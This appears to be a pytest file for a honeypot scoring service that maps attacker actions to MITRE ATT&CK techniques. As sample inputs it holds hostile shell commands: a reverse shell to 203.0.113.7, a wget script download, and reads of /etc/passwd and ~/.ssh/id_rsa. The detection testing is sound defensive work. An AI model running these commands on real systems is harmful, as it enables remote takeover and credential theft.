import re
from datetime import datetime, timedelta, timezone

from fastapi.testclient import TestClient

from cerberus import attack, scoring
from cerberus.api import create_app
from cerberus.db import make_engine, make_session_factory
from cerberus.models import Event

T0 = datetime(2026, 11, 23, 10, 0, tzinfo=timezone.utc)
KEY = "cle-de-test-0123456789"
H = {"X-API-Key": KEY}


def E(action="connect", payload="", secs=0):
    return Event(action=action, payload=payload, decoy_id=1, ts=T0 + timedelta(seconds=secs))


def test_technique_ids_are_well_formed_and_urls_correct():
    for t in attack.TECHNIQUES.values():
        assert re.fullmatch(r"T\d{4}(\.\d{3})?", t.id) and t.name and t.tactic
    assert attack.TECHNIQUES["T1003.008"].url == "https://attack.mitre.org/techniques/T1003/008/"
    assert attack.TECHNIQUES["T1110"].url == "https://attack.mitre.org/techniques/T1110/"


def test_mapping_stays_in_sync_with_scoring():
    # Si on ajoute une famille de détection ou une action sans technique, ce test échoue.
    assert set(attack.PATTERN_TECHNIQUES) == set(scoring.PATTERNS)
    assert set(attack.ACTION_TECHNIQUES) <= set(scoring.ACTION_POINTS)
    referenced = {i for ids in [*attack.ACTION_TECHNIQUES.values(), *attack.PATTERN_TECHNIQUES.values()] for i in ids}
    assert referenced <= set(attack.TECHNIQUES)             # aucun ID orphelin
    assert referenced == set(attack.TECHNIQUES)             # aucun ID inutilisé


def test_techniques_follow_observed_behaviour():
    assert scoring.score_events([E("connect")]).techniques == []            # un simple connect n'est pas une technique
    assert scoring.score_events([E("scan")]).techniques == ["T1046"]
    r = scoring.score_events([E("login_attempt", "root:x"), E("command", "wget http://x/y.sh")])
    assert r.techniques == ["T1059.004", "T1105", "T1110"]


def test_mapping_does_not_change_scores():
    # Valeurs établies avant l'ajout d'ATT&CK : l'annotation ne doit pas modifier la décision.
    assert scoring.score_events([E("command", "wget http://x/y.sh")]).score == 42
    assert scoring.score_events([E("connect")]).score == 8


def test_api_exposes_techniques_with_links():
    engine = make_engine("sqlite://"); sf = make_session_factory(engine)
    c = TestClient(create_app(sf, engine, KEY))
    c.post("/decoys", json={"name": "ssh-1", "kind": "ssh", "port": 2222}, headers=H)
    c.post("/events", json={"decoy": "ssh-1", "src_ip": "198.51.100.4", "action": "command",
                            "payload": "cat /etc/passwd; wget http://x/y.sh"}, headers=H)
    inc = c.get("/incidents", headers=H).json()[0]
    ids = [t["id"] for t in inc["techniques"]]
    assert ids == ["T1003.008", "T1059.004", "T1105"]
    t = next(t for t in inc["techniques"] if t["id"] == "T1105")
    assert t["name"] == "Ingress Tool Transfer" and t["url"].endswith("/T1105/")


def test_techniques_are_not_over_attributed():
    # Lire /etc/passwd n'est PAS du vol de clé privée ; chmod seul n'est pas un shell distant.
    passwd = scoring.score_events([E("connect", "cat /etc/passwd")])
    assert passwd.techniques == ["T1003.008"]
    chmod = scoring.score_events([E("connect", "chmod +x run.sh")])
    assert chmod.techniques == ["T1222.002"]
    keys = scoring.score_events([E("connect", "cat ~/.ssh/id_rsa")])
    assert keys.techniques == ["T1552.004"]
    revshell = scoring.score_events([E("connect", "bash -i >& /dev/tcp/203.0.113.7/4444 0>&1")])
    assert revshell.techniques == ["T1059.004"]
